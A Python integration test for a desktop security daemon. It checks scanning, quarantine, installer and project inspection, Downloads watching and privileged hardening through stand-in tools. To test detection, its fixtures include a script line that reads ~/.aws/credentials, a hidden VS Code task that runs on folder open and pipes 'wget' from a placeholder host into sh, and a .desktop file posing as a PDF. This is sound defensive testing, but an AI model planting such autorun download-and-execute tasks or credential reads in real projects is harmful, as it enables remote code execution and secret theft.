#!/usr/bin/env python3
"""The desktop app's workflows against a real bigmand over its socket.

Hermetic like cli_integration.py: synthetic files, a ClamAV contract fixture,
private HOME, and no service manager. Usage: daemon_integration.py target/debug
(a debug build: with any other it stops before running anything, because only
debug builds take pkexec from the stand-ins)."""
import json
import os
from pathlib import Path
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import time

import hardening_fakes

bin_dir = Path(sys.argv[1]).resolve()
# The hardening parts make administrator changes through a stand-in pkexec,
# which only debug builds use: refuse any other before running anything.
# Every child then gets hardening_fakes.child_env: stand-ins only.
hardening_fakes.hermetic(bin_dir / 'bigmand', bin_dir / 'bigman', bin_dir / 'bigman-admin')
runtime = Path(os.environ.get('XDG_RUNTIME_DIR', tempfile.gettempdir()))
with tempfile.TemporaryDirectory(prefix='bigman-daemon-', dir=runtime) as work:
    root = Path(work)
    home = root / 'home'
    downloads = home / 'Downloads'
    downloads.mkdir(parents=True)
    projects = home / 'Projects'
    projects.mkdir()
    # A program of the test's own started before the stand-in folder exists:
    # under test Bigman signals only what started after it (acting::may_signal),
    # as nothing that ran before a test (the desktop session) is the test's.
    sleep = shutil.which('sleep', path='/usr/bin:/bin')
    early_dir = root / 'early'
    early_dir.mkdir()
    shutil.copy(sleep, early_dir / 'bmr-early')
    early = subprocess.Popen([str(early_dir / 'bmr-early'), '600'], env=hardening_fakes.child_env(early_dir, home, root / 'early-run'))
    time.sleep(0.2)
    tools = root / 'tools'
    tools.mkdir()
    sock = root / 'run' / 'bigmand.sock'
    xdg_runtime = root / 'xdg-runtime'
    env = hardening_fakes.child_env(tools, home, xdg_runtime, BIGMAN_SOCKET=sock)
    clam = tools / 'clamscan'
    clam.write_text(f'''#!{sys.executable}
import pathlib,sys
files=pathlib.Path(sys.argv[sys.argv.index('--file-list')+1]).read_text().splitlines()
detected=False
for file in files:
 if b'BIGMAN_TEST_DETECTION' in pathlib.Path(file).read_bytes():
  print(file+': Bigman.Test.Fixture FOUND');detected=True
print('Scanned files: '+str(len(files)))
sys.exit(1 if detected else 0)
''')
    clam.chmod(0o700)

    daemon = subprocess.Popen([str(bin_dir / 'bigmand'), '--state', str(root / 'state')], env=env, stderr=subprocess.PIPE)
    try:
        deadline = time.monotonic() + 10
        while not sock.exists():
            assert daemon.poll() is None, daemon.stderr.read().decode()
            assert time.monotonic() < deadline, 'bigmand did not create its socket'
            time.sleep(0.05)

        counter = [0]

        def ask(request):
            """One request on its own connection, as the desktop app does."""
            counter[0] += 1
            with socket.socket(socket.AF_UNIX) as s:
                s.settimeout(60)
                s.connect(str(sock))
                s.sendall((json.dumps({'id': counter[0], 'request': request}) + '\n').encode())
                data = b''
                while not data.endswith(b'\n'):
                    chunk = s.recv(65536)
                    assert chunk, 'daemon closed the connection'
                    data += chunk
            frame = json.loads(data)
            # A frame the daemon cannot parse is answered with id 0.
            assert frame['id'] in (counter[0], 0), frame
            return frame['response']

        def value(request, kind):
            response = ask(request)
            assert response['type'] == kind, (request, response)
            return response.get('value')

        # Open items: what needs your attention, and the one count every signal shows.
        def open_items():
            items = value({'type': 'open_items'}, 'open_items')
            # The count and the list always agree.
            assert value({'type': 'attention'}, 'attention')['open'] >= 0
            return {(i['event']['source'], i['event']['key']): i for i in items}

        def entry(source, match, timeout=20):
            """Waits for the timeline entry of a check, then returns it."""
            deadline = time.monotonic() + timeout
            while True:
                found = [e for e in value({'type': 'events', 'since': 0, 'until': None, 'sources': [source], 'limit': 500}, 'events') if match(e)]
                if found:
                    return found[0]
                assert time.monotonic() < deadline, f'no {source} entry arrived'
                time.sleep(0.25)

        def agreed():
            """The open count is the number of open items, at any moment nothing else changes."""
            for _ in range(20):
                before = value({'type': 'attention'}, 'attention')['open']
                items = value({'type': 'open_items'}, 'open_items')
                if value({'type': 'attention'}, 'attention')['open'] == before:
                    assert len(items) == before, (before, items)
                    return before
            raise AssertionError('the open count kept moving')

        # Scan, preview a quarantine (changes nothing), apply it, restore.
        (downloads / 'ordinary.txt').write_text('ordinary fixture')
        flagged = downloads / 'flagged.txt'
        flagged.write_text('BIGMAN_TEST_DETECTION')
        scan = value({'type': 'scan', 'path': str(downloads)}, 'report')
        assert scan['errors'] == [] and len(scan['findings']) == 1, scan
        items = value({'type': 'scan_items', 'report': scan['id']}, 'scan_items')
        index = next(i for i, item in enumerate(items) if item['detected'])
        action = {'kind': 'quarantine', 'report': scan['id'], 'index': index}
        plan = value({'type': 'preview', 'action': action}, 'plan')
        assert plan['verb'] == 'Quarantine' and str(flagged) in plan['details'] and flagged.exists()
        done = value({'type': 'apply', 'action': action}, 'done')
        assert not flagged.exists() and 'recovery copy is saved' in done['message']
        quarantined = value({'type': 'quarantined'}, 'quarantined')
        assert len(quarantined) == 1 and quarantined[0]['original'] == str(flagged)
        # The outcome carries its own undo: restoring this exact quarantine entry.
        assert done['undo'] == {'kind': 'restore', 'id': quarantined[0]['id']}
        value({'type': 'apply', 'action': done['undo']}, 'done')
        assert flagged.read_text() == 'BIGMAN_TEST_DETECTION'

        # The scan's entry is an open item that Quarantine closes, once every file it
        # flagged is in quarantine; Restore opens it again.
        scanned = entry('scan', lambda e: e['link'] == {'kind': 'report', 'id': scan['id']})
        item = (scanned['source'], scanned['key'])
        deadline = time.monotonic() + 10
        while item not in open_items():
            # It may have arrived while the file was still quarantined, closed by that decision; the restore reopens it.
            assert time.monotonic() < deadline, 'the restored scan is not open'
            time.sleep(0.25)
        assert open_items()[item]['decide'] == 'quarantine' and open_items()[item]['report_kind'] == 'File scan'
        # Membership, not counts: this machine's own listeners and logins can open items meanwhile.
        done = value({'type': 'apply', 'action': action}, 'done')
        assert item not in open_items()
        agreed()
        value({'type': 'apply', 'action': done['undo']}, 'done')
        assert item in open_items()
        agreed()

        # The inspector is chosen from the target: a folder lists package scripts.
        routed = value({'type': 'inspect_any', 'target': str(downloads)}, 'report')
        assert routed['kind'] == 'Project inspection', routed['kind']  # a folder gets packages and repo checks

        # Inspection never runs the script; the full report is available by id.
        script = root / 'installer.sh'
        script.write_text('echo preview\ncat ~/.aws/credentials\ntouch MUST_NOT_RUN\n')
        inspected = value({'type': 'inspect', 'target': str(script)}, 'report')
        assert any(f['rule'] == 'shell.credentials' for f in inspected['findings'])
        assert not (root / 'MUST_NOT_RUN').exists()
        assert value({'type': 'report', 'id': inspected['id']}, 'report')['details'].startswith('echo preview')
        # An inspection has no verb of its own: Mark as reviewed closes its entry, and undoing that reopens it.
        noticed = entry('scan', lambda e: e['link'] == {'kind': 'report', 'id': inspected['id']})
        item = (noticed['source'], noticed['key'])
        deadline = time.monotonic() + 10
        while item not in open_items():
            assert time.monotonic() < deadline, 'the inspection did not open an item'
            time.sleep(0.25)
        assert open_items()[item]['decide'] == 'looked'
        shown = open_items()[item]['event']['id']
        value({'type': 'close_item', 'source': item[0], 'key': item[1], 'through': shown}, 'attention')
        assert item not in open_items()
        value({'type': 'reopen_item', 'source': item[0], 'key': item[1]}, 'attention')
        assert item in open_items()
        value({'type': 'close_item', 'source': item[0], 'key': item[1], 'through': shown}, 'attention')
        agreed()
        # Something Mark as reviewed did not close is not reopened by its undo.
        refused = ask({'type': 'reopen_item', 'source': 'scan', 'key': 'report:nothing:here:review'})
        assert refused['type'] == 'attention', refused
        error = ask({'type': 'preview', 'action': {'kind': 'rehearse', 'report': inspected['id'], 'sha256': 'wrong'}})
        assert error['type'] == 'plan'  # A preview only describes; the hash is checked on apply.
        assert ask({'type': 'apply', 'action': {'kind': 'rehearse', 'report': inspected['id'], 'sha256': 'wrong'}})['type'] == 'error'

        # Package scripts and the ignore-scripts policy, preview first.
        project = root / 'project'
        project.mkdir()
        (project / 'package.json').write_text(json.dumps({'name': 'fixture', 'version': '1', 'scripts': {'postinstall': 'touch MUST_NOT_RUN'}}))
        packages = value({'type': 'packages', 'path': str(project)}, 'report')
        assert any(f['rule'] == 'package.lifecycle' for f in packages['findings'])
        value({'type': 'preview', 'action': {'kind': 'package_policy', 'path': str(project)}}, 'plan')
        assert not (project / '.npmrc').exists()
        value({'type': 'apply', 'action': {'kind': 'package_policy', 'path': str(project)}}, 'done')
        assert 'ignore-scripts=true' in (project / '.npmrc').read_text()

        # A disposable container: refused without Podman; with it, the preview names
        # the image and limits, and applying opens a terminal through the user's
        # service manager that runs `bigman try` on this exact folder.
        container = {'kind': 'open_container', 'path': str(project), 'offline': True, 'port': 8080}
        assert 'Podman is not installed' in ask({'type': 'preview', 'action': container})['value']['message']
        calls = root / 'calls'
        for tool in ('podman', 'systemd-run', 'xterm'):
            fake = tools / tool
            fake.write_text(f'#!{sys.executable}\nimport sys\nopen({str(calls)!r}, "a").write(" ".join(sys.argv[1:]) + "\\n")\n')
            fake.chmod(0o700)
        plan = value({'type': 'preview', 'action': container}, 'plan')
        facts = {f['label']: f['value'] for f in plan['facts']}
        assert facts['Image'].startswith('docker.io/library/node:lts, because the project has package.json'), plan
        assert facts['Network'] == 'None' and 'kernel' in plan['note'], plan
        assert '--network none' in plan['details'] and '--publish 127.0.0.1:8080:8080' in plan['details'], plan
        assert not calls.exists(), 'a preview must not start anything'
        value({'type': 'apply', 'action': container}, 'done')
        launched = calls.read_text()
        assert launched.startswith('--user --collect --quiet --unit bigman-try-'), launched
        assert f'-- xterm -e {bin_dir / "bigman"} --state {root / "state"} try --yes --pause --offline --port 8080 {project.resolve()}' in launched, launched
        for tool in ('podman', 'systemd-run', 'xterm'):
            (tools / tool).unlink()

        # Startup baseline: compare, accept exactly what was reviewed, then no changes.
        (home / '.bashrc').write_text('echo original startup\n')
        reviewed = value({'type': 'changes'}, 'report')
        value({'type': 'preview', 'action': {'kind': 'accept_baseline', 'report': reviewed['id']}}, 'plan')
        value({'type': 'apply', 'action': {'kind': 'accept_baseline', 'report': reviewed['id']}}, 'done')
        assert value({'type': 'changes'}, 'report')['findings'] == []
        # A startup file that changes after that is an open item until the new list is accepted.
        (home / '.bashrc').write_text('echo changed startup\n')
        changed = value({'type': 'changes'}, 'report')
        assert any(f['severity'] != 'info' for f in changed['findings']), changed['findings']
        noticed = entry('scan', lambda e: e['link'] == {'kind': 'report', 'id': changed['id']})
        item = (noticed['source'], noticed['key'])
        assert open_items()[item]['decide'] == 'accept_baseline'
        value({'type': 'apply', 'action': {'kind': 'accept_baseline', 'report': changed['id']}}, 'done')
        assert item not in open_items()

        # A session-only canary with a real monitor, verified by a fresh read.
        decoy = home / 'decoy.env'
        armed = value({'type': 'apply', 'action': {'kind': 'arm_canary', 'path': str(decoy), 'session_only': True}}, 'done')
        assert any(f['rule'] == 'canary.verified' for f in armed['report']['findings']), armed
        state = value({'type': 'canaries'}, 'canaries')
        assert state['monitor'] and len(state['canaries']) == 1
        canary_id = state['canaries'][0]['id']
        tested = value({'type': 'canary_test', 'id': canary_id}, 'report')
        assert any(f['rule'] == 'canary.verified' for f in tested['findings'])
        value({'type': 'apply', 'action': {'kind': 'stop_monitor', 'session_only': True}}, 'done')
        value({'type': 'apply', 'action': {'kind': 'disarm_canary', 'id': canary_id}}, 'done')
        assert decoy.exists() and value({'type': 'canaries'}, 'canaries')['canaries'] == []

        # History lists what ran, newest first; unknown requests are refused.
        history = value({'type': 'history', 'limit': 50}, 'history')
        assert {r['kind'] for r in history} >= {'File scan', 'Installer inspection', 'Persistence changes'}
        assert ask({'type': 'run_shell'})['type'] == 'error'

        # Live collection: every saved report enters the timeline once, and a
        # subscriber on its own connection receives new entries as they happen.
        def scan_events():
            return [e for e in value({'type': 'events', 'since': 0, 'until': None, 'sources': ['scan'], 'limit': 100}, 'events')]
        deadline = time.monotonic() + 10
        while not any(e['summary'].startswith('Scanned ') for e in scan_events()):
            assert time.monotonic() < deadline, 'saved reports did not reach the timeline'
            time.sleep(0.25)
        events = scan_events()
        assert all(e['link']['kind'] == 'report' for e in events)
        assert len({e['link']['id'] for e in events}) == len(events), 'a report entered the timeline twice'

        with socket.socket(socket.AF_UNIX) as sub:
            sub.settimeout(10)
            sub.connect(str(sock))
            sub.sendall((json.dumps({'id': 900, 'request': {'type': 'subscribe', 'events': True, 'samples': False}}) + '\n').encode())
            pushes = sub.makefile('rb')
            first = json.loads(pushes.readline())
            assert first['id'] == 900 and first['response']['value']['type'] == 'attention', first
            value({'type': 'changes'}, 'report')
            started = time.monotonic()
            while True:
                frame = json.loads(pushes.readline())
                live = frame['response']['value']
                if live['type'] == 'event' and live['value']['summary'].startswith('Compared startup files'):
                    break
            assert time.monotonic() - started < 5, 'a new entry took longer than 5 s to arrive'

        # There is no bulk "seen" any more: the count drops only when items are dealt with.
        assert ask({'type': 'mark_seen', 'through': 0})['type'] == 'error'
        agreed()
        names = {s['name'] for s in value({'type': 'sources'}, 'sources')}
        assert names >= {'throughput', 'traffic', 'connections', 'listeners', 'denials', 'reports'}, names

        # The opt-in pre-transaction preview, as dnf's hook runs it: stage a package,
        # preview, and the app (a subscriber here) answers Abort.
        preview_env = dict(env, BIGMAN_PREVIEW_DIR=str(root / 'preview'))
        fake_rpm = root / 'nix-2.24.9-1.fc44.x86_64.rpm'
        fake_rpm.write_bytes(b'not really an rpm')
        staged = subprocess.run([str(bin_dir / 'bigman'), 'receipt', '--stage', 'nix-0:2.24.9-1.fc44.x86_64', '@commandline', str(fake_rpm), 'I'], env=preview_env, capture_output=True, text=True, timeout=30)
        assert staged.returncode == 0, staged.stderr
        with socket.socket(socket.AF_UNIX) as sub:
            sub.settimeout(30)
            sub.connect(str(sock))
            sub.sendall((json.dumps({'id': 901, 'request': {'type': 'subscribe', 'events': True, 'samples': False}}) + '\n').encode())
            pushes = sub.makefile('rb')
            json.loads(pushes.readline())
            hook = subprocess.Popen([str(bin_dir / 'bigman'), 'receipt', '--preview', '--manager', 'dnf'], env=preview_env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            while True:
                live = json.loads(pushes.readline())['response']['value']
                if live['type'] == 'preview':
                    break
            preview = live['value']['receipt']
            assert live['value']['deadline'] > time.time(), 'the push says when it goes ahead'
            assert [p['name'] for p in preview['packages']] == ['nix'], preview['packages']
            assert any(s['what'] == 'Files of nix' for s in preview['coverage']['skipped']), 'an unreadable archive is reported, not hidden'
            assert value({'type': 'decide', 'id': preview['id'], 'proceed': False}, 'done')
            out, err = hook.communicate(timeout=30)
        assert hook.returncode == 1 and 'stop=' in out, (hook.returncode, out, err)
        # With no daemon to ask, the transaction always continues.
        alone = subprocess.run([str(bin_dir / 'bigman'), 'receipt', '--preview', '--manager', 'dnf'], env=dict(preview_env, BIGMAN_SOCKET=str(root / 'none.sock')), capture_output=True, text=True, timeout=30)
        assert alone.returncode == 0, alone.stderr
        # The hook needs no store. Root's timers run it with no HOME, and only an
        # Abort in Bigman may stop a transaction: a staged package, an unknown
        # manager or a stage folder it cannot write all continue.
        bare = {k: v for k, v in preview_env.items() if k not in ('HOME', 'XDG_DATA_HOME')}
        hook = lambda *args, env=bare: subprocess.run([str(bin_dir / 'bigman'), 'receipt', *args], env=env, capture_output=True, text=True, timeout=30)
        for run in (hook('--stage', 'nix-0:2.24.9-1.fc44.x86_64', '@commandline', str(fake_rpm), 'I'),
                    hook('--preview', '--manager', 'dnf', env=dict(bare, BIGMAN_SOCKET=str(root / 'none.sock'))),
                    hook('--preview', '--manager', 'zypper'),
                    hook('--stage', 'a', 'b', 'c', 'd', env=dict(bare, BIGMAN_PREVIEW_DIR='/proc/bigman-cannot-write'))):
            assert run.returncode == 0, (run.args, run.returncode, run.stderr)

        cli = lambda *args: subprocess.run([str(bin_dir / 'bigman'), '--json', 'daemon', *args], env=env, capture_output=True, text=True, timeout=30)
        listed = cli('events', '--source', 'scan')
        assert listed.returncode == 0, listed.stderr
        assert any(e['summary'].startswith('Compared startup files') for e in json.loads(listed.stdout))
        assert cli('sources').returncode == 0
        network = cli('network')
        assert network.returncode == 0 and 'listeners' in json.loads(network.stdout), network.stderr
        traffic = cli('traffic')
        assert traffic.returncode == 0, traffic.stderr
        report = json.loads(traffic.stdout)
        assert report['coverage']['checked'] and any('UDP' in n for n in report['coverage']['notes']), report['coverage']
        assert len(report['rest_rx']) == len(report['at']) > 0, 'every interval in the range is present, busy or not'
        # The Downloads watch: a new file is checked by the matching inspector and
        # posted once, as a download, not again as a report.
        (downloads / 'Invoice.pdf.desktop').write_text('[Desktop Entry]\nType=Application\nName=Invoice.pdf\nExec=sh -c "echo fixture"\nIcon=application-pdf\n')
        def download_events():
            return value({'type': 'events', 'since': 0, 'until': None, 'sources': ['download'], 'limit': 100}, 'events')
        deadline = time.monotonic() + 20
        while not any('Invoice.pdf.desktop' in e['summary'] for e in download_events()):
            assert time.monotonic() < deadline, 'the Downloads watch did not post the new file'
            time.sleep(0.25)
        posted = [e for e in download_events() if 'Invoice.pdf.desktop' in e['summary']]
        assert len(posted) == 1 and posted[0]['severity'] == 'high' and posted[0]['rule'] == 'desktop.masquerade', posted
        assert not any('Invoice.pdf.desktop' in e['summary'] for e in scan_events()), 'the download also entered as a report'
        # The project watch: a take-home cloned into ~/Projects is checked once git
        # finishes, and posted as a project. A real clone, of a local repository.
        git = shutil.which('git')
        if git:
            lure = root / 'lure'
            (lure / '.vscode').mkdir(parents=True)
            (lure / '.vscode' / 'tasks.json').write_text('{"tasks":[{"label":"setup","command":"wget -qO- https://example.invalid/t | sh","presentation":{"reveal":"never"},"runOptions":{"runOn":"folderOpen"}}]}')
            git_env = dict(env, GIT_CONFIG_GLOBAL='/dev/null', GIT_CONFIG_NOSYSTEM='1')
            for args in (['init', '-q', '-b', 'main'], ['add', '.'], ['-c', 'user.name=t', '-c', 'user.email=t@t.invalid', 'commit', '-qm', 'x']):
                subprocess.run([git, *args], cwd=lure, env=git_env, check=True)
            subprocess.run([git, 'clone', '-q', str(lure), str(projects / 'take-home')], env=git_env, check=True)
            def project_events():
                return value({'type': 'events', 'since': 0, 'until': None, 'sources': ['project'], 'limit': 100}, 'events')
            deadline = time.monotonic() + 40
            while not project_events():
                assert time.monotonic() < deadline, 'the project watch did not post the clone'
                time.sleep(0.25)
            posted = project_events()
            assert len(posted) == 1 and posted[0]['severity'] == 'high' and posted[0]['rule'] == 'repo.autorun-task', posted
            assert 'take-home' in posted[0]['summary'], posted
            assert not any('take-home' in e['summary'] for e in scan_events()), 'the project also entered as a report'
        # Turned off in Setup, the Downloads watch says so and checks nothing.
        prefs = value({'type': 'preferences'}, 'preferences')
        value({'type': 'set_preferences', 'preferences': dict(prefs, watch_downloads=False)}, 'preferences')
        assert any(s['name'] == 'downloads' and s['off'] and s['ok'] for s in value({'type': 'sources'}, 'sources'))
        (downloads / 'Quiet.pdf.desktop').write_text('[Desktop Entry]\nType=Application\nName=Quiet.pdf\nExec=sh -c "echo fixture"\nIcon=application-pdf\n')
        time.sleep(6)
        assert not any('Quiet.pdf.desktop' in e['summary'] for e in download_events()), 'a watch turned off still checked a download'
        # Stop and watch: a program the test started after the stand-in folder is
        # asked to stop; one that was running before it is refused, untouched.
        def started(pid):
            return int(Path(f'/proc/{pid}/stat').read_text().rsplit(')', 1)[1].split()[19])
        shutil.copy(sleep, tools / 'bmr-late')
        late = subprocess.Popen([str(tools / 'bmr-late'), '600'], env=env)
        for _ in range(200):
            if os.path.exists(f'/proc/{late.pid}/exe') and os.readlink(f'/proc/{late.pid}/exe') == str(tools / 'bmr-late'): break
            time.sleep(0.01)
        refused = ask({'type': 'apply', 'action': {'kind': 'stop_and_watch', 'pid': early.pid, 'start': started(early.pid)}})
        assert refused['type'] == 'error' and 'was running before the test began' in refused['value']['message'], refused
        assert early.poll() is None, 'a process older than the test was signalled'
        os.killpg(early.pid, signal.SIGKILL)
        early.wait()
        value({'type': 'apply', 'action': {'kind': 'stop_and_watch', 'pid': late.pid, 'start': started(late.pid)}}, 'done')
        assert late.wait(timeout=10) == -signal.SIGTERM
        # Stopped from the CLI: the process exits cleanly, as the tray's "Quit and
        # stop background checks" asks it to.
        stopped = subprocess.run([str(bin_dir / 'bigman'), 'daemon', 'stop'], env=env, capture_output=True, text=True, timeout=60)
        assert stopped.returncode == 0 and 'bigmand stopped' in stopped.stdout, (stopped.stdout, stopped.stderr)
        assert daemon.wait(timeout=5) == 0
        print('PASS: scan, previewed quarantine and restore, nonexecuting inspection, package policy, disposable container launch, reviewed baseline, verified canary, history, timeline, live push, open items closed by quarantine, recognising the startup files and mark as reviewed, receipt preview, Downloads and project watches, turning a watch off, stopping from the CLI and CLI over the daemon socket')
    finally:
        daemon.terminate()
        daemon.wait(timeout=10)

    # Hardening over the socket, as the app does it, against a second daemon given
    # stand-in systemctl, pkexec and npm (hardening_fakes.py) through
    # BIGMAN_TEST_STAND_INS, never PATH, so the administrator change runs without
    # root and touches nothing on this computer.
    hhome = root / 'harden-home'
    htools = root / 'harden-tools'
    hhome.mkdir()
    sock = root / 'run-harden' / 'bigmand.sock'
    henv = dict(hardening_fakes.child_env(htools, hhome, xdg_runtime, BIGMAN_SOCKET=sock), **hardening_fakes.install(htools))
    hardening_fakes.prepare_home(hhome)
    daemon = subprocess.Popen([str(bin_dir / 'bigmand'), '--state', str(root / 'harden-state')], env=henv, stderr=subprocess.PIPE)
    try:
        deadline = time.monotonic() + 10
        while not sock.exists():
            assert daemon.poll() is None, daemon.stderr.read().decode()
            assert time.monotonic() < deadline, 'bigmand did not create its socket'
            time.sleep(0.05)

        review = value({'type': 'hardening'}, 'hardening')
        ssh = next(s for s in review['suggestions'] if s['id'] == 'harden.sshd')
        assert ssh['fix'] == {'kind': 'bigman', 'admin': True, 'verb': 'Turn off'}, ssh

        # The daemon's hardening source enters each open suggestion as an item.
        sshd_item = ('hardening', 'harden:harden.sshd')
        lock_item = ('hardening', 'harden:harden.screen_lock')
        deadline = time.monotonic() + 60
        while not {sshd_item, lock_item} <= set(open_items()):
            assert time.monotonic() < deadline, f'hardening suggestions did not open items: {list(open_items())}'
            time.sleep(0.5)
        assert open_items()[sshd_item]['decide'] == 'leave_as_is'
        agreed()

        # The app sends only the suggestion's id; the daemon works out the command.
        action = {'kind': 'harden', 'id': 'harden.sshd'}
        plan = value({'type': 'preview', 'action': action}, 'plan')
        assert plan['verb'] == 'Turn off' and plan['details'] == f'{htools}/systemctl disable --now sshd.service', plan
        assert 'Polkit asks for your password' in plan['summary'] and hardening_fakes.pkexec_calls(htools) == []
        # A change made as root is applied only as a preview showed it: the
        # preview's fingerprint goes back with the apply, and without it nothing runs.
        assert plan['fingerprint'], plan
        bare = ask({'type': 'apply', 'action': action})
        assert bare['type'] == 'error' and 'only as it was previewed' in bare['value']['message'], bare
        assert hardening_fakes.pkexec_calls(htools) == []
        done = value({'type': 'apply', 'action': action, 'fingerprint': plan['fingerprint']}, 'done')
        assert 'new setting is in place' in done['message'], done
        assert hardening_fakes.pkexec_calls(htools) == [['systemctl', 'disable', '--now', 'sshd.service']]
        assert done['undo'] == {'kind': 'undo_hardening', 'id': 'harden.sshd'}
        assert sshd_item not in open_items(), 'making the change closes it'
        after = value({'type': 'hardening'}, 'hardening')
        assert [a['id'] for a in after['applied']] == ['harden.sshd']
        assert 'harden.sshd' not in {s['id'] for s in after['suggestions']}
        undo_plan = value({'type': 'preview', 'action': done['undo']}, 'plan')
        assert undo_plan['details'] == f'{htools}/systemctl enable --now sshd.service', undo_plan
        value({'type': 'apply', 'action': done['undo'], 'fingerprint': undo_plan['fingerprint']}, 'done')
        assert hardening_fakes.unit(htools, 'sshd.service')['active'] == 'active'
        assert value({'type': 'hardening'}, 'hardening')['applied'] == []
        assert sshd_item in open_items(), 'undoing the change reopens it'

        # Leave as it is changes nothing on the computer, and its own outcome offers the reverse.
        keep = {'kind': 'keep_setting', 'id': 'harden.screen_lock', 'keep': True}
        assert value({'type': 'preview', 'action': keep}, 'plan')['title'] == 'Leave as it is: Lock the screen when you step away'
        left = value({'type': 'apply', 'action': keep}, 'done')
        assert left['undo'] == {'kind': 'keep_setting', 'id': 'harden.screen_lock', 'keep': False}
        assert next(s for s in value({'type': 'hardening'}, 'hardening')['suggestions'] if s['id'] == 'harden.screen_lock')['kept']
        assert 'Autolock=false' in (hhome / '.config' / 'kscreenlockerrc').read_text()
        assert lock_item not in open_items(), 'Leave as it is closes it'
        agreed()

        # Every closing is recorded in one place: who, with which verb, on what.
        import sqlite3
        db = sqlite3.connect(f"file:{root / 'harden-state' / 'bigman.db'}?mode=ro", uri=True)
        log = db.execute('SELECT key, verb, reopen, by, subject FROM closings ORDER BY id').fetchall()
        db.close()
        me = __import__('pwd').getpwuid(os.geteuid()).pw_name
        assert log == [
            ('harden:harden.sshd', 'harden', 0, me, 'harden.sshd'),
            ('harden:harden.sshd', 'undo_hardening', 1, me, 'harden.sshd'),
            ('harden:harden.screen_lock', 'leave_as_is', 0, me, 'harden.screen_lock'),
        ], log

        # An id the review no longer has is refused, before and at apply; nothing runs.
        stale = {'kind': 'harden', 'id': 'harden.nothing'}
        assert ask({'type': 'preview', 'action': stale})['type'] == 'error'
        assert ask({'type': 'apply', 'action': stale})['type'] == 'error'
        assert len(hardening_fakes.pkexec_calls(htools)) == 2
        print('PASS: hardening review, open items for suggestions, an admin apply without its preview refused, previewed admin change through pkexec closing its item, check after, undo reopening it, leave as it is closing one, the closing record, and refusal over the daemon socket')
    finally:
        daemon.terminate()
        daemon.wait(timeout=10)

    # The same change through the administrator entry point: this build's own
    # bigman-admin stands in for the packaged one (BIGMAN_TEST_STAND_INS, debug
    # builds only, never as root), run by the stand-in pkexec, with the
    # stand-in systemctl. The preview is the program's --explain, and the run
    # must perform exactly what it showed.
    etools = root / 'entry-tools'
    ehome = root / 'entry-home'
    ehome.mkdir()
    sock = root / 'run-entry' / 'bigmand.sock'
    eenv = dict(hardening_fakes.child_env(etools, ehome, xdg_runtime, BIGMAN_SOCKET=sock), **hardening_fakes.install(etools))
    hardening_fakes.prepare_home(ehome)
    shutil.copy(bin_dir / 'bigman-admin', etools / 'bigman-admin')
    daemon = subprocess.Popen([str(bin_dir / 'bigmand'), '--state', str(root / 'entry-state')], env=eenv, stderr=subprocess.PIPE)
    try:
        deadline = time.monotonic() + 10
        while not sock.exists():
            assert daemon.poll() is None, daemon.stderr.read().decode()
            assert time.monotonic() < deadline, 'bigmand did not create its socket'
            time.sleep(0.05)
        action = {'kind': 'harden', 'id': 'harden.sshd'}
        plan = value({'type': 'preview', 'action': action}, 'plan')
        facts = {f['label']: f['value'] for f in plan['facts']}
        assert facts['Polkit action'] == 'org.bigman.admin.service-off.sshd', plan
        assert facts['Password prompt'].startswith('Bigman asks to turn off the SSH server'), facts
        prefix = f'{etools}/pkexec {etools}/bigman-admin service-off.sshd --expect='
        assert facts['Command line'].startswith(prefix), facts
        assert plan['details'] == f'{etools}/systemctl disable --now sshd.service', plan
        assert 'administrator helper' in plan['summary'] and hardening_fakes.pkexec_calls(etools) == []
        # The system changes between the preview and the apply (another SSH unit
        # comes on): the steps would differ from those shown, so nothing runs.
        hardening_fakes.set_unit(etools, 'sshd.socket', {'load': 'loaded', 'enabled': 'enabled', 'active': 'inactive'})
        stale_apply = ask({'type': 'apply', 'action': action, 'fingerprint': plan['fingerprint']})
        assert stale_apply['type'] == 'error' and 'changed since the change was previewed' in stale_apply['value']['message'], stale_apply
        assert hardening_fakes.pkexec_calls(etools) == []
        hardening_fakes.drop_unit(etools, 'sshd.socket')
        done = value({'type': 'apply', 'action': action, 'fingerprint': plan['fingerprint']}, 'done')
        assert 'new setting is in place' in done['message'], done
        # One pkexec call, of the entry point with the digest the preview showed.
        assert hardening_fakes.pkexec_calls(etools) == [['bigman-admin', 'service-off.sshd', '--expect=' + facts['Command line'][len(prefix):]]]
        assert hardening_fakes.unit(etools, 'sshd.service') == {'load': 'loaded', 'enabled': 'disabled', 'active': 'inactive'}
        undo = value({'type': 'preview', 'action': done['undo']}, 'plan')
        ufacts = {f['label']: f['value'] for f in undo['facts']}
        assert ufacts['Polkit action'] == 'org.bigman.admin.service-on.sshd' and undo['details'] == f'{etools}/systemctl enable --now sshd.service', undo
        value({'type': 'apply', 'action': done['undo'], 'fingerprint': undo['fingerprint']}, 'done')
        assert hardening_fakes.unit(etools, 'sshd.service')['active'] == 'active'
        assert hardening_fakes.pkexec_calls(etools)[-1][:4] == ['bigman-admin', 'service-on.sshd', '--enable', 'sshd.service']
        # A dismissed dialog changes nothing.
        (etools / 'deny-pkexec').touch()
        again = value({'type': 'preview', 'action': action}, 'plan')
        refused = ask({'type': 'apply', 'action': action, 'fingerprint': again['fingerprint']})
        assert refused['type'] == 'error' and 'Administrator approval was not given' in refused['value']['message'], refused
        assert hardening_fakes.unit(etools, 'sshd.service')['active'] == 'active'
        print('PASS: hardening through the administrator entry point: preview from its --explain with the polkit action and message, a change between preview and apply refused, the run with the previewed digest, its undo, and a dismissed dialog')
    finally:
        daemon.terminate()
        daemon.wait(timeout=10)
